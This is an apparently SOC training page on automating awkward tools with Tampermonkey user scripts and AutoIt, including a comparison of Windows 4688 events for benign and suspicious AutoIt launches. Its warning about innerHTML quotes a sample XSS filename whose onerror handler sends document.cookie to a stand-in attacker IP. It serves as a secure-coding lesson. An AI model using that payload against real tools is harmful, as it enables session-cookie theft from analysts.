---
title: "Fixing Web Pages and the Desktop — User Scripts with Tampermonkey and Greasemonkey, Windows Automation with AutoIt, and Choosing the Right Small Tool"
tags:
  - training
  - blue-team
  - soc
  - automation
  - micro-automation
  - soc-operations
---

# Fixing Web Pages and the Desktop — User Scripts with Tampermonkey and Greasemonkey, Windows Automation with AutoIt, and Choosing the Right Small Tool { #javascript-autoit }

!!! abstract "What this page covers"
    The previous page fixed the things you **type** and **look up**. This page closes the section with the two most powerful — and most demanding — micro-automation tools: **user scripts**, small pieces of JavaScript that a browser extension (Tampermonkey, Greasemonkey, Violentmonkey) injects into chosen pages so you can change an awkward web tool however you like, and **AutoIt**, a Windows scripting language that drives desktop programs by pressing keys, clicking buttons and filling fields for you. It walks through three complete user scripts line by line — an "expand all notes" button for a case tool that hides every note behind a little triangle, lookup links added next to every IP address in an alert (with the regular expression broken down token by token and the reason you must never use `innerHTML` on alert data), and a guard that refuses to save a form that still contains a `<PLACEHOLDER>` — and two AutoIt scripts: the key-notation basics, and a script that copies a CSV of containment actions into a legacy desktop shift-log application. It then turns the tables: attackers love AutoIt too, so you'll read a Windows **event 4688** for a suspicious AutoIt launch and see how to tell it from your own. It ends with a decision table for choosing the right small tool, the section summary, and the 2026 view (Manifest V3 and Chrome's per-extension **Allow User Scripts** switch, AutoIt in ATT&CK as T1059.010, Power Automate and AI agents as alternatives).

!!! note "Labels"
    **[Supplement]** = practical material you need to know, **[Correction]** = a commonly repeated claim that is wrong or outdated, **[Changed]**/**[Caution]** = what has changed recently and what is risky to do the old way. The organisation (Saltbush Freight), hostnames, usernames, case numbers, internal URLs, page structures, file paths, the "WatchLog" desktop application, IPs and all timings are invented for illustration (`.example`, documentation and private IPs). Public tools are named only to describe what they do; mentioning them is not an endorsement.

## The 8 key points { #key-points }

1. A **user script** is a small JavaScript file that a **user-script manager** extension (Tampermonkey on most browsers, Greasemonkey on Firefox, Violentmonkey) runs on the pages you choose. It can change a web page in any way: open everything that is collapsed, add buttons, links and menus, check fields before saving.
2. Every user script starts with a **metadata block** (`// ==UserScript==`). The `@match` line decides which pages it runs on — keep it as **narrow** as possible — and `@grant none` means it needs no special extension powers.
3. User scripts are the answer when a tool you can't change is slow to use: one "expand all" button can replace 20+ clicks per large case. They are **not** the answer when the tool has a setting, an API or a vendor fix — try those first.
4. Alert and case data is **attacker-controlled text**. A user script that builds HTML from it with `innerHTML` can run an attacker's script in your SOC session. Build elements with `createElement` and set `textContent`; URL-encode values with `encodeURIComponent`.
5. A user script is **code with access to everything on the page**. Review it, keep it in a team repository, pin versions, and don't install random scripts from public collections on a SOC browser.
6. **AutoIt** is a free Windows scripting language that can start programs, wait for windows, type keystrokes, click controls, read and write files and much more. It is the tool of last resort for **thick-client** programs with no web interface and no API.
7. Prefer AutoIt's **control** functions (`ControlSetText`, `ControlClick`) and **window waits** (`WinWaitActive`) over blind keystrokes (`Send`) and fixed pauses (`Sleep`): they hit the right field even if a window moves or loads slowly.
8. Attackers use AutoIt heavily (ATT&CK **T1059.010**). Run your own scripts from a known, approved path so that an `AutoIt3.exe` started from a user's `Temp` folder (Windows **event 4688** / Sysmon **event 1**) stands out as the alert it should be.

## Why this matters in a SOC { #why }

Most SOC tools are bought, not built, and you have to live with their design. A case tool that opens every note folded shut, an alert page with IP addresses you can't click, a closure form that happily saves `<HOST>` as a hostname, a decades-old desktop application that a regulator still requires you to fill in by hand — none of these will be fixed by the vendor this year, and none of them is big enough for a SOAR project. They just make every case a little slower and every shift a little more irritating. The [human capital model](../soc-life/burnout-human-capital.md) is clear about what that does over time: friction you can't control drains morale, and creativity — fixing the friction yourself — is one of the things that turns the loop back the right way.

User scripts and AutoIt let one analyst fix that friction **for the whole team**, usually in an afternoon. They are also real code running with your privileges inside your most sensitive tools, so they need the same care as any other code — and because attackers use exactly the same techniques, understanding them makes you a better detector as well as a faster analyst.

## User scripts: changing any web page { #user-scripts }

### The idea { #user-scripts-idea }

An analogy: a web page is like a printed form handed to you by someone else. You can't reprint it, but you can lay a clear sheet of plastic on top with your own notes, arrows and extra boxes drawn on it. A user script is that sheet of plastic: the page underneath is unchanged on the server, but **in your browser**, every time the page loads, your script redraws parts of it the way you want.

Technically, a browser extension called a **user-script manager** watches the pages you visit. When a page's address matches a script's rules, the manager **injects** the script's JavaScript into that page. The script can then do anything the page's own JavaScript could do: read and change the page's elements (the DOM, the browser's live model of the page), add buttons and links, react to clicks and keys, and even call the page's own functions.

The common managers are:

| Manager | Browsers | Notes |
| --- | --- | --- |
| Tampermonkey | Chrome, Edge, Firefox, Safari, Opera | The most widely used; free, closed source; has an enterprise-friendly feature set |
| Greasemonkey | Firefox only | The original user-script manager, open source |
| Violentmonkey | Chrome, Edge, Firefox | Open source, lighter |

Scripts written for one usually work in the others, because they share the same metadata format. Public collections such as Greasy Fork host thousands of ready-made scripts; they are useful for **learning** how others solve a problem, but read the caution about installing them on SOC machines below.

### What a user script can fix { #user-scripts-uses }

- **Open everything that is collapsed** — notes, log entries, details panels — with one click instead of twenty.
- **Add buttons, icons and links** — a lookup link beside every IP, a "copy as case note" button, a link from an alert to the matching asset record.
- **Add custom menus** — Tampermonkey shows menu entries a script registers with `GM_registerMenuCommand` in its toolbar menu; a script can also build its own right-click style menu on the page.
- **Validate fields** — refuse to save a form that is missing a value or still contains a placeholder.
- **Highlight** — colour rows by severity, flag internal versus external IPs, make the "assigned to me" cases stand out.
- **Rearrange** — move the three fields you always need to the top of a cluttered page.

It is not the easiest technique on this section's list — you need to read a little JavaScript and understand how a page is built — but it is sometimes the **only** way to fix a tool you don't control.

### The metadata block { #metadata }

Every user script begins with a comment block that tells the manager what the script is and where to run it. This is the header of the first worked example below:

```javascript
// ==UserScript==
// @name         Saltbush cases — expand all notes
// @namespace    https://soc.saltbush.example/userscripts
// @version      1.2
// @description  Adds an Expand/Collapse all button to case note pages
// @match        https://cases.saltbush.example/case/*/notes
// @grant        none
// @run-at       document-idle
// ==/UserScript==
```

Line by line:

- `// ==UserScript==` and `// ==/UserScript==` — the start and end markers. Everything between them is read by the manager, not by the browser.
- `@name` — what you see in the manager's list. Start it with your organisation and tool so a reviewer instantly knows what it is for.
- `@namespace` — together with `@name`, makes the script unique, so two scripts with the same name from different authors don't overwrite each other. Any URL you control works.
- `@version` — the manager uses this to decide whether an update is newer. Increase it every time you change the script.
- `@description` — one sentence of what it does.
- `@match https://cases.saltbush.example/case/*/notes` — **the most important line.** The script runs only on pages whose address fits this pattern; `*` stands for "anything here", so it matches `/case/48213/notes` and `/case/50117/notes`, but not `/case/48213/close` or any other site. A lazy `@match *://*/*` would inject your code into **every** page you visit, including your bank and your identity provider.
- `@grant none` — the script asks for no special manager functions (such as `GM_xmlhttpRequest`, which can make requests to other sites). It runs like the page's own JavaScript and nothing more. Request a grant only when you need it, and treat a script that asks for many as a red flag.
- `@run-at document-idle` — run after the page has finished loading, so the elements the script looks for exist.

### Worked example 1 — "expand all notes" { #expand-all }

Saltbush Freight's case tool opens every case with all notes **collapsed**: each note shows only its title and a small triangle, and you click the triangle to read it. A phishing campaign case has 34 notes. Reading the history means 34 small, precise clicks — and collapsing them again for the handover means 34 more. One analyst writes this script and shares it with the team.

First, the analyst opens the browser's developer tools (F12 → Elements) on a case page and finds how a note is built:

```html
<div class="note collapsed" data-note-id="9921">
  <span class="note-toggle">▸</span>
  <span class="note-title">2026-11-30 21:14Z — isolated WKS-FIN-07 via EDR</span>
  <div class="note-body">…</div>
</div>
```

So every note is a `div` with the class `note`; a folded note also has the class `collapsed`; and the clickable triangle has the class `note-toggle`. That is all the script needs to know.

```javascript
(function () {
  'use strict';

  const btn = document.createElement('button');
  btn.textContent = 'Expand all notes';
  btn.style.cssText = 'position:fixed;top:8px;right:8px;z-index:9999';

  let expanded = false;

  btn.addEventListener('click', () => {
    expanded = !expanded;
    document.querySelectorAll('.note').forEach((note) => {
      const collapsed = note.classList.contains('collapsed');
      if (collapsed === expanded) {
        note.querySelector('.note-toggle').click();
      }
    });
    btn.textContent = expanded ? 'Collapse all notes' : 'Expand all notes';
  });

  document.body.appendChild(btn);
})();
```

Line by line:

- `(function () { ... })();` — wraps the code in a function that runs immediately. Variables inside it stay private and can't clash with the page's own variables.
- `'use strict';` — makes JavaScript stricter about mistakes (for example, using a variable you never declared becomes an error instead of silently creating a global). Good habit in every script.
- `document.createElement('button')` — creates a new button element. It doesn't appear yet; it only exists in memory.
- `btn.textContent = 'Expand all notes';` — sets the label. `textContent` treats the value as plain text, never as HTML (more on why that matters in example 2).
- `btn.style.cssText = 'position:fixed;top:8px;right:8px;z-index:9999';` — pins the button to the top-right corner of the window, above everything else, so it is visible however far you scroll.
- `let expanded = false;` — remembers the current state: are we showing all notes or none?
- `btn.addEventListener('click', () => { ... });` — the code inside runs every time the button is clicked.
- `expanded = !expanded;` — flips the state. First click: `true` (we want everything open).
- `document.querySelectorAll('.note')` — finds every element with the class `note` on the page; `.forEach((note) => {...})` runs the next lines once for each.
- `const collapsed = note.classList.contains('collapsed');` — is this note folded right now?
- `if (collapsed === expanded)` — the one clever line. If we want everything **open** (`expanded` is `true`), we must click the notes that are **folded** (`collapsed` is `true`). If we want everything **closed** (`expanded` is `false`), we must click the notes that are **open** (`collapsed` is `false`). In both cases the note needs a click exactly when the two values are equal.
- `note.querySelector('.note-toggle').click();` — clicks the note's own triangle. Why click instead of simply removing the `collapsed` class? Because many tools load a note's body **when** the triangle is clicked; removing the class would show an empty box. Clicking the real control lets the tool do whatever it normally does.
- `btn.textContent = expanded ? 'Collapse all notes' : 'Expand all notes';` — updates the label to describe what the **next** click will do.
- `document.body.appendChild(btn);` — finally puts the button on the page.

What you see: the case page loads exactly as before, plus a small **Expand all notes** button in the top-right corner. One click and all 34 notes open in chronological order; the button now reads **Collapse all notes**. For a large incident, that is 30+ clicks saved every time someone reads the case, and — just as important — nobody skips note 17 because they got tired of clicking.

How to install it: in Tampermonkey's dashboard choose **Create a new script**, paste the whole file (metadata block plus code), and save. In a team, distribute it from an internal repository instead (see [managing scripts as a team](#team-scripts)).

### Worked example 2 — lookup links next to every IP, safely { #ip-links }

The SIEM's alert page shows fields in a table, but IP addresses are plain text. Every lookup means select → copy → open the asset database → paste. This script adds two small links after every cell that contains an IPv4 address: one to the internal asset database and one to a 24-hour SIEM search.

```javascript
// ==UserScript==
// @name         Saltbush SIEM — internal lookup links on alerts
// @namespace    https://soc.saltbush.example/userscripts
// @version      1.0
// @match        https://siem.saltbush.example/alert/*
// @grant        none
// ==/UserScript==

(function () {
  'use strict';

  const ipv4 = /\b(?:\d{1,3}\.){3}\d{1,3}\b/;
  const lookups = [
    ['asset', 'https://cmdb.saltbush.example/search?ip='],
    ['24h',   'https://siem.saltbush.example/search?range=24h&q='],
  ];

  document.querySelectorAll('td.field-value').forEach((cell) => {
    const m = cell.textContent.match(ipv4);
    if (!m) return;
    for (const [label, base] of lookups) {
      const a = document.createElement('a');
      a.href = base + encodeURIComponent(m[0]);
      a.textContent = ' [' + label + ']';
      a.target = '_blank';
      a.rel = 'noopener';
      cell.appendChild(a);
    }
  });
})();
```

The regular expression first, token by token — `\b(?:\d{1,3}\.){3}\d{1,3}\b`:

| Token | Meaning |
| --- | --- |
| `\b` | A **word boundary**: the match must start where a "word" character (letter, digit, underscore) begins, so we don't start in the middle of a longer number |
| `(?:` … `)` | A group that is **not captured** — used only so the next quantifier applies to everything inside it |
| `\d{1,3}` | One to three digits |
| `\.` | A literal dot (a plain `.` would mean "any character") |
| `{3}` | The group "digits then a dot" exactly three times: `203.` `0.` `113.` |
| `\d{1,3}` | The last octet: one to three digits |
| `\b` | Another word boundary, so `203.0.113.88` matches but the match doesn't continue into trailing digits |

Testing it against sample cell contents:

| Cell text | Match? | Why |
| --- | --- | --- |
| `203.0.113.88` | ✅ `203.0.113.88` | Four groups of digits separated by dots |
| `src=10.40.0.5:51544` | ✅ `10.40.0.5` | The `:` is not a word character, so the boundary holds and the port is left out |
| `198.51.100` | ❌ | Only three groups |
| `wks-fin-07` | ❌ | No digits-and-dots pattern |
| `build 10.0.19045.1` | ❌ | `19045` has five digits; `\d{1,3}` can't take it and there is no boundary inside it, so no start position works |
| `agent/1.2.3.4` | ✅ `1.2.3.4` — **false match** | A four-part version number looks exactly like an IP to this pattern |
| `999.1.1.1` | ✅ — but not a real IP | The pattern doesn't check that each octet is 0–255 |

The last two rows are deliberate lessons. The pattern is **good enough for building convenience links**: a stray link next to a version number costs nothing, and a lookup for `999.1.1.1` simply returns no result. It would **not** be good enough for a detection rule or a blocking script, where you would validate each octet (or, better, use a proper IP-parsing function) — the same "precision depends on what the match is used for" lesson as the [regular expressions page](../detection-rules/alerting-methods-regex.md).

Now the code:

- `const lookups = [[label, base], ...]` — each lookup is a label and the URL up to where the value goes, like the smart-keyword templates on the [previous page](forms-keywords.md#keyword-set). Both are **internal** systems; the script never sends anything outside the organisation.
- `document.querySelectorAll('td.field-value')` — every table cell with the class `field-value` (found, as before, with the developer tools).
- `const m = cell.textContent.match(ipv4); if (!m) return;` — read the cell's text and look for an IP; skip cells without one.
- `document.createElement('a')` — create a link element.
- `a.href = base + encodeURIComponent(m[0]);` — the link target is the base URL plus the IP, **URL-encoded**. For an IP it changes nothing, but if you later reuse the script for usernames or URLs, characters such as `&` and `=` won't break the address.
- `a.textContent = ' [' + label + ']';` — the visible text, set as plain text.
- `a.target = '_blank'; a.rel = 'noopener';` — open in a new tab, and stop the new page from getting a handle back to the alert page.
- `cell.appendChild(a);` — add the link at the end of the cell.

What you see: a cell that read `203.0.113.88` now reads `203.0.113.88 [asset] [24h]`. Clicking **[24h]** opens `https://siem.saltbush.example/search?range=24h&q=203.0.113.88` in a new tab.

!!! danger "Why the script never uses `innerHTML`"
    It would be shorter to write `cell.innerHTML += ' <a href="' + base + m[0] + '">[asset]</a>'`. Don't. Everything in an alert — a user agent, a URL path, an email subject, a filename, a DNS query — can be **chosen by the attacker**. Suppose an alert shows a filename that the attacker named `invoice<img src=x onerror="fetch('https://203.0.113.50/c?'+document.cookie)">.pdf`. A script that reads the cell and writes it back with `innerHTML` turns that text into a real HTML element, and its `onerror` code runs **inside the analyst's SIEM session** — possibly sending the session cookie to the attacker (the same session theft as T1539, Steal Web Session Cookie). The SIEM itself escapes the text correctly; your user script would have undone that protection. Rules for every SOC user script: create elements with `createElement`, set text with `textContent`, set links through `href` with `encodeURIComponent`, and never pass page text to `innerHTML`, `eval` or `document.write`.

### Worked example 3 — refuse to save a placeholder { #placeholder-guard }

The [form-fill profiles](forms-keywords.md#form-profiles) on the previous page leave ugly placeholders such as `<HOST>` and `<USER>` for the analyst to replace. The case tool has no validation, so once in a while a case is closed with `Affected host: <HOST>`. This script stops that on the closure page:

```javascript
// @match        https://cases.saltbush.example/case/*/close
(function () {
  'use strict';
  const form = document.querySelector('form#closure');
  if (!form) return;

  form.addEventListener('submit', (e) => {
    const bad = [...form.querySelectorAll('input, textarea')]
      .filter((f) => /<[A-Z ]+>/.test(f.value));
    if (bad.length > 0) {
      e.preventDefault();
      bad.forEach((f) => { f.style.outline = '3px solid red'; });
      alert(bad.length + ' field(s) still contain a <PLACEHOLDER>. Fill them in before closing.');
    }
  });
})();
```

- `document.querySelector('form#closure')` — the closure form (its `id` is `closure`); `if (!form) return;` stops quietly if the page layout ever changes.
- `form.addEventListener('submit', (e) => {...})` — runs just before the form is sent.
- `[...form.querySelectorAll('input, textarea')]` — every text input and text box in the form, turned into a normal array so we can filter it.
- `.filter((f) => /<[A-Z ]+>/.test(f.value))` — keep the fields whose value contains `<`, one or more capital letters or spaces, then `>`: `<HOST>`, `<USER>`, `<FIRST NAME>`. Normal text such as `a < b` or `<br>` (lower case) doesn't match.
- `e.preventDefault();` — cancels the save.
- `f.style.outline = '3px solid red'` — outlines each offending field in red.
- `alert(...)` — tells the analyst why.

What you see: you press **Close case** with `<HOST>` still in the host field; nothing is saved, the field gets a red border, and a dialog says `1 field(s) still contain a <PLACEHOLDER>. Fill them in before closing.`

!!! tip "[Supplement] A user script is a convenience, not a control"
    This check runs in **your** browser and only if the script is installed. An analyst without it, or an API client, can still save a placeholder. Use the script as a quick fix while you ask the tool's owner for **server-side** validation — the real control — and keep it as a reminder of why the request matters.

### Managing user scripts as a team { #team-scripts }

A user script that saves a whole team time quickly becomes something the team **depends on**, and something with full access to your case tool. Treat it like code:

- **Keep scripts in a team repository** with review before changes, and install them from there. Tampermonkey can check an `@updateURL`/`@downloadURL` for new versions; point it at your internal repository, never at a public site.
- **Narrow `@match`, `@grant none` where possible**, and no external requests unless reviewed.
- **Expect breakage.** When the vendor changes the page's HTML, `.note-toggle` may no longer exist. Write scripts so they fail quietly (the `if (!form) return;` pattern) and note in the script which version of the tool it was tested on.
- **Prefer real fixes.** If the case tool has a setting to expand notes by default, an API, or a vendor feature request process, use them; the user script is the bridge until then.
- **Know your browser policy.** Many organisations block user-script managers by default; get the manager and the scripts approved, and deployed through managed browser policy.

## AutoIt: automating Windows desktop programs { #autoit }

### When you need it { #autoit-when }

Everything so far lives in the browser. But some SOC work still happens in **thick clients** — programs installed on Windows with their own windows and buttons and no web page to script: a legacy asset tool, a vendor's management console, a regulated shift log that must be filled in by hand, an old ticketing client. When such a program has no API and no import function, the last option is to make the computer **operate the program for you**, the way you would: start it, wait for its window, click buttons, type into fields.

**AutoIt** is a free scripting language for exactly that. It can run programs, wait for and control windows, send keystrokes and mouse actions, fill and click specific controls, read and write files, show its own simple GUI menus and dialogs, talk to the network, and much more. Scripts are plain text files (`.au3`) run by `AutoIt3.exe`, or compiled into a standalone `.exe`. It looks intimidating at first, but a handful of functions do most of the work, and a dozen lines can do a lot.

An analogy: a user script is a sheet of plastic over one web form; AutoIt is a patient robot sitting at your keyboard. The robot can work any program, but it only knows what you told it — if a window appears late or a field moves, it will happily type into the wrong place unless you taught it to check first.

### Worked example 1 — the basics and the key notation { #autoit-basics }

This short script starts Notepad, writes a shift-handover heading with today's date, selects it all and copies it to the clipboard:

```autoit
Run("notepad.exe")
WinWaitActive("[CLASS:Notepad]", "", 10)
Send("Shift handover " & @YEAR & "-" & @MON & "-" & @MDAY & "{ENTER}")
Send("Open cases: IR-4502, IR-4511{ENTER}")
Sleep(300)
Send("^a")
Send("^c")
```

Line by line:

- `Run("notepad.exe")` — starts the program and carries on immediately; it does **not** wait for the window.
- `WinWaitActive("[CLASS:Notepad]", "", 10)` — pauses until a window of the class `Notepad` is active, for up to 10 seconds. `[CLASS:...]` identifies the window by its internal class name rather than its title, which changes ("Untitled - Notepad", "notes.txt - Notepad"). Without this line, the next keystrokes might go to whatever window had focus — your SIEM, an email, a chat.
- `Send("Shift handover " & @YEAR & "-" & @MON & "-" & @MDAY & "{ENTER}")` — types text as if on the keyboard. `&` joins strings; `@YEAR`, `@MON`, `@MDAY` are built-in macros for today's date (local time — for UTC timestamps you would use a date function or let the receiving tool stamp the time); `{ENTER}` presses Enter.
- `Sleep(300)` — waits 300 milliseconds. Use pauses sparingly; they are guesses.
- `Send("^a")` and `Send("^c")` — `^` means **Ctrl**, so this is Ctrl+A (select all) then Ctrl+C (copy).

The modifier and special-key notation inside `Send`:

| Notation | Meaning | Example | Does |
| --- | --- | --- | --- |
| `^` | Ctrl | `Send("^s")` | Ctrl+S (save) |
| `+` | Shift | `Send("+{UP 2}")` | Shift+Up twice — extend a selection two lines up |
| `!` | Alt | `Send("!f")` | Alt+F — open the File menu |
| `#` | Windows key | `Send("#r")` | Win+R — the Run dialog |
| `{KEY n}` | Press a key n times | `Send("{DOWN 6}{ENTER}")` | Move down six menu items and choose |
| `{TAB}`, `{ESC}`, `{F5}` | Named keys | `Send("{TAB}{ENTER}")` | Next control, then press it |

Because `^ + ! #` are special, typing them literally needs either braces (`{+}`) or the raw flag: `Send("C:\Temp\a+b.txt", 1)` sends the text exactly as written. Forgetting this is a classic bug — a hostname with a `+` in it turns into Shift presses.

What you see: Notepad opens, two lines appear as if typed very fast, the text highlights, and the clipboard now holds the heading ready to paste into a chat or email.

### Worked example 2 — copying containment actions into a desktop shift log { #autoit-watchlog }

Saltbush must record every containment action in **WatchLog**, an old Windows desktop application that the compliance team requires. It has no import and no API. At the end of each night shift, an analyst retypes 10–25 actions from the case tool into WatchLog, one dialog at a time: about 40 seconds each, 10–15 minutes a night, and frequent typos in case numbers. The case tool can export the night's actions as CSV:

```text
case,time_utc,action
IR-4502,2026-12-01T21:14Z,Isolated WKS-FIN-07 via EDR
IR-4511,2026-12-01T22:40Z,Blocked promo.weekly-deals.example on proxy
IR-4511,2026-12-01T22:47Z,Purged 41 copies of phishing email from mailboxes
```

First the analyst opens AutoIt's **Window Info** tool (`Au3Info.exe`, shipped with AutoIt), hovers over WatchLog's fields and buttons, and notes how each control is identified: the main window title is `WatchLog - Shift Register`, the **New entry** button is `[NAME:btnNewEntry]`, and the dialog's fields are `[NAME:txtCase]`, `[NAME:txtTimeUtc]`, `[NAME:txtAction]` and `[NAME:btnSave]`. (The `NAME:` form works for .NET Windows Forms applications; other programs expose a class and instance such as `[CLASS:Edit; INSTANCE:2]`.)

```autoit
#include <File.au3>
#include <FileConstants.au3>

Local $aRows
If Not _FileReadToArray("C:\SOC\handover\actions.csv", $aRows, $FRTA_NOCOUNT, ",") Then
    MsgBox(16, "WatchLog import", "Cannot read actions.csv")
    Exit 1
EndIf

Run("C:\Program Files\WatchLog\WatchLog.exe")
Local $hWnd = WinWaitActive("WatchLog - Shift Register", "", 30)
If $hWnd = 0 Then Exit 2

For $i = 1 To UBound($aRows) - 1
    ControlClick($hWnd, "", "[NAME:btnNewEntry]")
    If WinWaitActive("New entry", "", 10) = 0 Then Exit 3
    ControlSetText("New entry", "", "[NAME:txtCase]", $aRows[$i][0])
    ControlSetText("New entry", "", "[NAME:txtTimeUtc]", $aRows[$i][1])
    ControlSetText("New entry", "", "[NAME:txtAction]", $aRows[$i][2])
    ControlClick("New entry", "", "[NAME:btnSave]")
    WinWaitClose("New entry", "", 10)
Next

MsgBox(64, "WatchLog import", UBound($aRows) - 1 & " entries added")
```

Line by line:

- `#include <File.au3>` and `#include <FileConstants.au3>` — load AutoIt's standard file functions and the named constants they use (like `$FRTA_NOCOUNT`).
- `Local $aRows` — declare a variable. AutoIt variables start with `$`; the `a` prefix is a naming habit meaning "array".
- `_FileReadToArray("...actions.csv", $aRows, $FRTA_NOCOUNT, ",")` — read the CSV into `$aRows`. Because we gave a delimiter (`,`), each line is split into columns, so `$aRows` becomes a **two-dimensional** table: `$aRows[1][0]` is `IR-4502`, `$aRows[1][2]` is `Isolated WKS-FIN-07 via EDR`. `$FRTA_NOCOUNT` means row 0 is simply the first line of the file (our header), not a count.
- `If Not ... Then MsgBox(16, ...) Exit 1` — if the file is missing, show an error box (16 = the red stop icon) and quit with exit code 1. Failing loudly is better than half-importing.
- `Run("C:\Program Files\WatchLog\WatchLog.exe")` — start the program.
- `Local $hWnd = WinWaitActive("WatchLog - Shift Register", "", 30)` — wait up to 30 seconds for the main window, and keep its **handle** (a unique ID for that exact window) in `$hWnd`. If it never appears, the function returns 0 and `If $hWnd = 0 Then Exit 2` stops the script.
- `For $i = 1 To UBound($aRows) - 1` — loop over the data rows. `UBound` gives the number of rows (4 here: header + 3); we start at 1 to skip the header and stop at the last index, 3.
- `ControlClick($hWnd, "", "[NAME:btnNewEntry]")` — click the **New entry** button **directly**, by its identity, not by screen position. It works even if the window has moved or is partly covered.
- `If WinWaitActive("New entry", "", 10) = 0 Then Exit 3` — wait for the dialog; give up cleanly if it doesn't appear.
- `ControlSetText(..., "[NAME:txtCase]", $aRows[$i][0])` and the next two lines — put the case number, time and action text straight into each field. Unlike `Send`, this doesn't depend on which field has focus and doesn't misread `+` or `^` in the text.
- `ControlClick("New entry", "", "[NAME:btnSave]")` — press **Save**.
- `WinWaitClose("New entry", "", 10)` — wait until the dialog has closed before starting the next row, so two entries never overlap.
- `MsgBox(64, ..., UBound($aRows) - 1 & " entries added")` — an information box (64 = the "i" icon): `3 entries added`.

What you see: WatchLog opens, the **New entry** dialog flickers open and closed three times, and a box reports `3 entries added`. The nightly 10–15 minutes becomes about 30 seconds, and the case numbers are now exactly those in the case tool. The analyst still opens WatchLog afterwards and glances at the three new rows — the script copies, the human checks.

Weak points the analyst writes into the script's header comment:

- A comma **inside** an action ("Blocked a.example, b.example") splits into an extra column. Export with a different delimiter (tab) or quote handling, or keep actions comma-free.
- If the workstation locks, `ControlSetText` often still works but `Send` and mouse actions don't; run it while unlocked.
- If WatchLog is upgraded and the control names change, the script stops at `Exit 3` instead of typing into the wrong place — that is why every wait has a timeout and a check.
- Never put credentials in an AutoIt script. A compiled AutoIt `.exe` can be decompiled, and plain `.au3` files are readable by anyone with access to the folder.

### Prefer controls and waits over keystrokes and sleeps { #autoit-robust }

The difference between a script that works in a demo and one that works every night:

| Fragile | Robust | Why |
| --- | --- | --- |
| `Send("IR-4502")` | `ControlSetText(..., "[NAME:txtCase]", "IR-4502")` | `Send` types into whatever has focus; a pop-up or a moved cursor sends your text elsewhere |
| `MouseClick("left", 412, 230)` | `ControlClick($hWnd, "", "[NAME:btnSave]")` | Screen coordinates change with resolution, scaling and window position |
| `Sleep(2000)` | `WinWaitActive("New entry", "", 10)` | A fixed pause is too long on a fast day and too short on a slow one |
| No checks | `If ... = 0 Then Exit 3` | A script that can't find what it expects should stop, not guess |

### The other side: attackers use AutoIt too { #autoit-attackers }

AutoIt's strengths — a single signed interpreter, easy GUI and keyboard control, scripts that can be compiled to an `.exe` — make it popular with malware authors. MITRE ATT&CK lists it as **Command and Scripting Interpreter: AutoHotKey & AutoIT (T1059.010)**, with loaders and stealers (DarkGate and Lumma Stealer among them) that drop a copy of `AutoIt3.exe` alongside an obfuscated script, often renamed, in a user-writable folder.

So the same tool you use for WatchLog is a detection opportunity. Windows **event 4688** ("A new process has been created") is written to the Security log every time a process starts — if "Audit Process Creation" is enabled, and with the full command line only if the "Include command line in process creation events" policy is on. Attackers care about it because it records every program they launch; defenders rely on it for exactly that reason (Sysmon **event 1** records the same with hashes and the parent command line). Compare two events:

```text
EventID:            4688
SubjectUserName:    a.nguyen
NewProcessName:     C:\Program Files (x86)\AutoIt3\AutoIt3.exe
CommandLine:        "C:\Program Files (x86)\AutoIt3\AutoIt3.exe" "\\soc-files.saltbush.example\tools\watchlog-import.au3"
ParentProcessName:  C:\Windows\explorer.exe
TokenElevationType: %%1938
```

```text
EventID:            4688
SubjectUserName:    m.lee
NewProcessName:     C:\Users\m.lee\AppData\Local\Temp\pkg7\Fairy.pif
CommandLine:        Fairy.pif  k
ParentProcessName:  C:\Windows\System32\cmd.exe
TokenElevationType: %%1938
```

Field by field:

- `SubjectUserName` — who started it. `a.nguyen` is a SOC analyst; `m.lee` is in accounts payable, where nobody automates desktop programs.
- `NewProcessName` — the program. The first is the standard AutoIt install path. The second has an innocent-looking name and an odd extension (`.pif`) in a `Temp` folder; on its own that proves nothing, but the Sysmon **event 1** for the same process would show its `OriginalFileName` as `AutoIt3.exe` — the file's version information gives it away even when it is renamed.
- `CommandLine` — the first runs a named script from the SOC's approved share. The second passes a single meaningless file name (`k`), a common pattern for an obfuscated AutoIt script.
- `ParentProcessName` — `explorer.exe` means a person double-clicked it. `cmd.exe` launching from `Temp` usually means a script or installer chain started it.
- `TokenElevationType: %%1938` — a limited (non-elevated) token in both; not a differentiator here.

The lesson for your own automation: run AutoIt only from a **known, approved path**, by known users, with scripts in a known share — and have your detection engineers allow-list exactly that. Then any other `AutoIt3.exe` (by hash, by `OriginalFileName`, or by command-line shape) is a high-fidelity alert instead of noise you have trained yourself to ignore. If your organisation uses application control, get AutoIt approved for the SOC's path only.

## Choosing the right small tool { #choosing }

Across this section, each annoyance has a natural tool. Start at the top and go down only if the easier option can't do it:

| Annoyance | First choice | If that can't do it | Last resort |
| --- | --- | --- | --- |
| The same text again and again | Email template / Quick Parts / case-tool template | Text expander | — |
| The same form fields | Case-tool templates or default values | Form-fill profile (manual mode) | User script that pre-fills |
| Looking a value up | Smart keyword | Right-click lookup extension | User script adding links |
| A web tool that is slow to use | A setting or vendor fix | User script | — |
| Data that must go from one system to another | API + script or SOAR | Browser automation (e.g. Playwright) | AutoIt / desktop automation |
| A desktop program with no API | Vendor import or API | Power Automate for desktop, AutoHotkey or AutoIt | — |

The ordering principle: **the closer to the data, the sturdier the automation**. An API call doesn't care what the screen looks like; a user script breaks when the HTML changes; a desktop macro breaks when a dialog moves. Use the sturdiest option that's available to you — but don't let "the proper fix will come one day" stop you from saving the team an hour a day **now**.

## Section summary: improving workflow { #summary }

SOC work is full of small annoyances that sit outside the alert workflow — retyping, re-searching, re-clicking, re-entering — and each has a simple fix. Form-fill profiles and templates stop the retyping; smart keywords and right-click lookups make every search one action; form caching rescues lost notes; user scripts reshape awkward web tools; AutoIt and its relatives drive desktop programs. Together they turn ten clicks into one and make even the tiny tasks feel effortless.

Two attitudes make this work. First, **take initiative**: if there's a part of your job you hate, it is probably slowing your colleagues down too, and fixing it is exactly the kind of creative, empowered work that keeps a SOC healthy. Count it, fix it, share it. Second, **don't deny yourself the right tools** — but get them the right way: approved, reviewed, narrowly scoped and kept in a shared place, because every one of these tools runs with your access to your most sensitive systems.

## The 2026 view { #trends }

!!! success "[2026 Current] Still valid"
    User scripts and AutoIt both still work and are still used in SOCs for exactly these jobs. Tampermonkey, Greasemonkey and Violentmonkey are maintained; AutoIt's current release (3.3.16.1, from 2022) still runs on current Windows. The principles — narrow `@match`, never `innerHTML` on untrusted text, controls and waits instead of blind keystrokes, scripts kept and reviewed as team code, the sturdiest option first — are current good practice.

!!! info "[Changed] What has changed"
